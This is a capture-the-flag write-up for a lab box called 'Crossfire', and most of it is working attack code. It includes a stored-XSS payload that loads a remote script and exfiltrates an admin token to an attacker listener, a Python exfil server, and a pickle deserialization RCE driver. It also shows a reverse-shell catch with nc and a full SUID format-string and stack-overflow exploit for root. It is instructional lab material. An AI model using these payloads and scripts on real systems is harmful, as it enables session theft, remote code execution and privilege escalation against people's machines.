![cover](images/crossfire/cover.jpg)

## Overview

<strong>Difficulty:</strong> Hard | <strong>OS:</strong> Linux | <strong>Points:</strong> 80

Crossfire is a support ticketing application on three vhosts. The support site accepts tickets from anyone, and a headless review bot opens every ticket with a valid admin session. The intended path is XSS in a ticket, a token exfil from the bot, and a pickle import in the admin API. After the first shell we found the seeded admin credentials in the app source, so later runs log in directly and skip the bot. The finish is a custom SUID binary with a format string leak and a stack overflow. It was the longest box of the event.

![Crossfire on the NestCon platform](images/crossfire/platform_page.png)

## Recon

```bash
# Nmap 7.98 scan initiated Sun Dec 13 15:37:58 2026 as: nmap -Pn -p- --min-rate 2000 -T4 -oN nmap_full.txt 10.10.99.14
Warning: 10.10.99.14 giving up on port because retransmission cap hit (6).
Nmap scan report for 10.10.99.14
Host is up (0.21s latency).
Not shown: 65034 closed tcp ports (conn-refused), 498 filtered tcp ports (no-response)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
8080/tcp open  http-proxy

# Nmap done at Sun Dec 13 15:38:52 2026 -- 1 IP address (1 host up) scanned in 54.71 seconds
```

Three vhosts share the host: crossfire.ulfr is a public marketing page, support.crossfire.ulfr has a ticket form with no account requirement, and admin.crossfire.ulfr serves /admin/login. We mapped all three to the IP. The support form is the surface that matters.

![nmap and the three Crossfire vhosts](images/crossfire/t1_recon.png)

![the Crossfire public site](images/crossfire/public_site.png)

## The ticket surface and the review bot

Every ticket is opened in ID order by a review bot. The bot runs HeadlessChrome with a valid admin session, and it renders the ticket body. That makes the ticket text a stored XSS sink aimed at a privileged browser rather than a human.

The rendering mode changed during the event. At first the raw body was injected and inline script tags executed. After a redeploy the body was rendered through innerHTML, so inline scripts stopped executing. Attribute handlers still fired. The reliable vector after the change was an img onerror that injects a script element:

```bash
<img src=x onerror="var s=document.createElement('script');s.src='http://10.10.0.186:8898/bot.js';document.body.appendChild(s)">
```

The image request itself is blocked by the bot, but the error event fires and the external script loads. We avoided alert() because it freezes the headless browser forever. The script used fetch only. Same origin requests do not need CORS, so /api/token answered with the admin session in scope:

```bash
fetch('/api/token', {credentials:'include'})
  .then(r => r.json())
  .then(t => fetch('http://10.10.0.186:8898/leak', {
    method: 'POST',
    body: btoa(JSON.stringify(t)) + '\n' + btoa(document.documentElement.outerHTML)
  }));
```

The token JSON and page HTML went to our listener as base64. The listener is a small threaded HTTP server:

```bash
import http.server
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        print(self.rfile.read(n).decode(errors="replace"), flush=True)
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self, *a): pass
http.server.ThreadingHTTPServer(("0.0.0.0", 8898), H).serve_forever()
```

<strong>Download:</strong> [exfil.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/crossfire/exfil.py)

That gave us the CSRF value and the session pair the import endpoint checks. We replayed /api/import from our own box and the unpickle ran as support.

![the Crossfire support ticket portal](images/crossfire/support_site.png)

## The admin shortcut

The bot route works, but it is slow and flaky. After the first shell we read the application source. It seeds the admin account and carries the credentials in plain text. The grep that found the seed block:

```bash
$ grep -A2 "users" loot/src.py
"INSERT OR IGNORE INTO users(username,password_hash,role) VALUES(?,?,?)"
```

The seed credentials are ops-admin / T0paz-Archive-61. A fresh spawn does not need the bot at all. Log in, ask for the CSRF token, import:

```bash
$ curl -s -X POST http://10.10.99.14/admin/login -H 'Host: admin.crossfire.ulfr' \
    --data "username=ops-admin&password=T0paz-Archive-61" -c jar.txt
$ CSRF=$(curl -s -b jar.txt -H 'Host: admin.crossfire.ulfr' http://10.10.99.14/api/token | jq -r .csrf)
$ curl -s -X POST http://10.10.99.14/api/import -H 'Host: admin.crossfire.ulfr' \
    -H "X-CSRF-Token: $CSRF" -d "{\"bundle\": \"<base64 pickle bundle>\"}"
{"status":"imported"}
```

![the admin login with the leaked credentials](images/crossfire/admin_login_filled.png)

![logged into the Crossfire admin panel](images/crossfire/admin_dashboard.png)

## The import sink and the pickle

The import handler is the bug. It is an authenticated automation endpoint that accepts Python native serialization without restricting global constructors. From the exfiltrated source at loot/src.py:

```bash
@app.route("/api/import", methods=["POST", "OPTIONS"])
@host_required(ADMIN_HOST)
@admin_login_required
def api_import():
    if request.method == "OPTIONS":
        return "", 204
    # Vulnerability for the exercise: an authenticated automation import accepts
    # Python's native object serialization without restricting global constructors.
    if request.headers.get("X-CSRF-Token") != session.get("csrf"):
        abort(403)
    encoded = request.get_json(silent=True, force=False) or {}
    blob = base64.b64decode(encoded.get("bundle", ""), validate=True)
    pickle.loads(blob)  # noqa: S301 - intentionally vulnerable CTF service
    return jsonify(status="imported")
```

Two generator rules matter. The payload class must implement __reduce__ and return os.system with the command. Passing posix.system(cmd) as the object runs the command in the generator and hangs. The bundle is base64, so extract it with cut -d= -f2- and not -f2, because the short form truncates the padding and the server answers 500 with an incorrect padding error.

```bash
#!/usr/bin/env python3
"""Direct RCE driver via curl: admin login -> csrf -> pickle import as support user."""
import base64, json, os, subprocess, sys

TARGET = "http://10.10.99.14"
HOST = "admin.crossfire.ulfr"
JAR = "/tmp/cf-jar2.txt"
MKDIR = os.path.dirname(os.path.abspath(__file__))

def bundle(cmd):
    # pickle protocol 4 payload; generated inline to stay self-contained
    import pickle
    class RCE:
        def __reduce__(self):
            return (os.system, (cmd,))
    return base64.b64encode(pickle.dumps(RCE(), protocol=4)).decode()

def curl(args, timeout=120):
    out = subprocess.run(["curl", "-s", "-m", str(timeout), "-H", "Host: " + HOST,
                          "-c", JAR, "-b", JAR] + args,
                         capture_output=True, text=True)
    return out.stdout, out.stderr

def login():
    out, _ = curl(["-X", "POST", TARGET + "/admin/login",
                   "--data", "username=ops-admin&password=T0paz-Archive-61"])
    return out

def token():
    out, _ = curl([TARGET + "/api/token"])
    try:
        return json.loads(out)["csrf"]
    except Exception:
        return None

def imp(csrf, b):
    out, _ = curl(["-X", "POST", TARGET + "/api/import",
                   "-H", "Content-Type: application/json",
                   "-H", "X-CSRF-Token: " + csrf,
                   "--data", json.dumps({"bundle": b})])
    return out

def run(cmd):
    login()
    csrf = token()
    if not csrf:
        print("NO CSRF"); sys.exit(1)
    b = bundle(cmd)
    out = imp(csrf, b)
    print("CSRF=%s IMPORT=%r" % (csrf[:12], out[:120]))
    return out

if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "--file":
        cmd = open(sys.argv[2]).read()
    else:
        cmd = sys.argv[1] if len(sys.argv) > 1 else "id"
    run(cmd)
```

## User flag

A bundle that starts a reverse shell landed on our listener as support. The container has no curl, so output came back over the shell or over urllib in the pickle command.

```bash
$ nc -lvnp 4444
Listening on 0.0.0.0 4444
Connection received on 10.10.99.14 36774
bash: cannot set terminal process group (19): Inappropriate ioctl for device
bash: no job control in this shell
support@f7325a51e7fa:/opt/crossfire/app$ cat /home/support/user.txt
nestcon{crossfire_user_e216f0bc3c2d}
```

We are uid 1000, support, and the working directory is the application tree at /opt/crossfire/app. That is how the source with the admin credentials became readable.

![the pickle shell as support and the user flag](images/crossfire/t2_user.png)

## The SUID surface

```bash
$ find / -perm -4000 -type f 2>/dev/null
/usr/local/bin/maintctl
$ ls -la /usr/local/bin/maintctl
-rwsr-xr-x 1 root root 14392 Nov 8 00:08 /usr/local/bin/maintctl
```

<strong>Download:</strong> [drive.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/crossfire/drive.py)

maintctl is custom. We copied the binary off the box through a small POST listener and replayed it locally to pin the offsets.

```bash
import http.server, sys
OUT = "/tmp/wulfpack/crossfire/maintctl.bin"
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        d = self.rfile.read(n)
        open(OUT, "ab").write(d)
        print(f"got {n} bytes, total {len(open(OUT,'rb').read())}", flush=True)
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self, *a): pass
http.server.ThreadingHTTPServer(("0.0.0.0", 8899), H).serve_forever()
```

```bash
got 14392 bytes, total 14392
```

The binary asks for a diagnostic label, prints it with printf, then asks for a maintenance note and reads it with read. That is a format string and a stack overflow in one process.

```bash
12a4: lea rax,[rbp-0x90]     ; our label buffer
12ac: call 1060 <printf@plt>    ; printf(buf), the format string
12d4: lea rax,[rbp-0x50]     ; 0x50 byte note buffer
12d8: mov edx,0x200          ; read 0x200 bytes into it, the overflow
12e5: call 1070 <read@plt>
```

The format string leaks the stack canary at %23$p and a saved return address at %25$p. The binary base is the leaked return address minus 0x131f. The target is a dead helper at base + 0x11b9 that calls execve("/bin/bash", ["bash", "-p"], NULL).

## Privilege escalation: leak and overflow in one process

The canary is fresh for every exec, so the leak and the exploit have to happen in the same run. The driver opens a pty, runs the SUID binary, sends the format string, parses the two leaks, then sends the note payload in the same process. The payload bytes are the note read. Nothing else may be written between the leak and the payload.

```bash
#!/usr/bin/env python3
import os, pty, struct, time, subprocess, urllib.request, re, tty, termios

def post(tag, data):
    try:
        urllib.request.urlopen("http://10.10.0.186:8898/" + tag, data=data.encode(), timeout=5)
    except Exception:
        pass

master, slave = pty.openpty()
tty.setraw(master, termios.TCSANOW)
p = subprocess.Popen(["/usr/local/bin/maintctl"], stdin=slave, stdout=slave, stderr=slave, close_fds=True)
os.close(slave)
time.sleep(0.4)

os.write(master, b"X%23$p.%25$p\n")
buf = b""
deadline = time.time() + 8
while b"Maintenance note:" not in buf and time.time() < deadline:
    try:
        buf += os.read(master, 4096)
    except OSError:
        break
m = re.search(rb"X(0x[0-9a-f]+)\.(0x[0-9a-f]+)", buf)
if not m:
    post("fail", "NO LEAK")
    raise SystemExit(1)
canary = int(m.group(1), 16); ret = int(m.group(2), 16)
base = ret - 0x131f; target = base + 0x11b9
post("leak", f"canary={hex(canary)} base={hex(base)} target={hex(target)}")

payload = b"A" * 0x48 + struct.pack("<Q", canary) + b"B" * 8 + struct.pack("<Q", target) + b"\n"
os.write(master, payload)
# wait for the bash prompt
buf = b""
deadline = time.time() + 8
while b"bash" not in buf and time.time() < deadline:
    try:
        buf += os.read(master, 4096)
    except OSError:
        break
post("shell", buf.decode(errors="replace")[-400:])
time.sleep(0.5)
os.write(master, b"echo ROOTCHECK; id; cat /root/root.txt; echo DONE\n")
out = b""
deadline = time.time() + 8
while b"DONE" not in out and time.time() < deadline:
    try:
        d = os.read(master, 4096)
        if not d: break
        out += d
    except OSError:
        break
post("root", out.decode(errors="replace"))
```

Run by hand, the label X%23$p.%25$p comes back as two hex values: the stack canary and a saved return address. The driver run on the target:

```bash
$ python3 cfx_pwn3.py
canary=0x624148f3c7438200 base=0x5a9d9ed9b000 target=0x5a9d9ed9c1b9
bash-5.2# echo ROOTCHECK; id; cat /root/root.txt; echo DONE
ROOTCHECK
uid=1000(support) gid=1000(support) euid=0(root) groups=1000(support)
nestcon{crossfire_root_91a6e712366a}DONE
```

<strong>Download:</strong> [cfx_pwn3.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/crossfire/cfx_pwn3.py)

The shell is real bash with euid 0. The sleep after the payload matters. Without it the overflow read eats the follow up commands and nothing comes back.

![the format string leak and the root shell](images/crossfire/t3_root.png)

## Flags

```bash
user  nestcon{crossfire_user_e216f0bc3c2d}
root  nestcon{crossfire_root_91a6e712366a}
```

Crossfire rewards patience. The bot's browser context is the privilege you need for the first shell, and a dead code path in a SUID binary is a ROP target with extra steps. The source leak turned the first half into a two minute login.

## Attack chain

```bash
Nmap --> 22, 80, 8080; crossfire.ulfr, support., admin.
  |
  v
support ticket body --> headless review bot (admin session)
  |
  v
innerHTML kills inline script --> img onerror + external script
  |
  v
fetch /api/token (credentials:include) --> POST token JSON + page HTML to listener
  |
  v
replay POST /api/import with csrf --> pickle.loads --> RCE as support
  |
  +--> shortcut: source at /opt/crossfire/app --> ops-admin / T0paz-Archive-61
  |      --> direct admin login --> own /api/import loop
  |
  v
user flag
  |
  v
find / -perm -4000 --> /usr/local/bin/maintctl (SUID root, custom)
  |
  v
printf(buf) --> %23$p canary, %25$p ret --> base = ret - 0x131f
  |
  v
read() BOF --> 0x48 A + canary + 8 B + base + 0x11b9
  |
  v
dead helper execve("/bin/bash", ["bash","-p"]) --> root flag

```
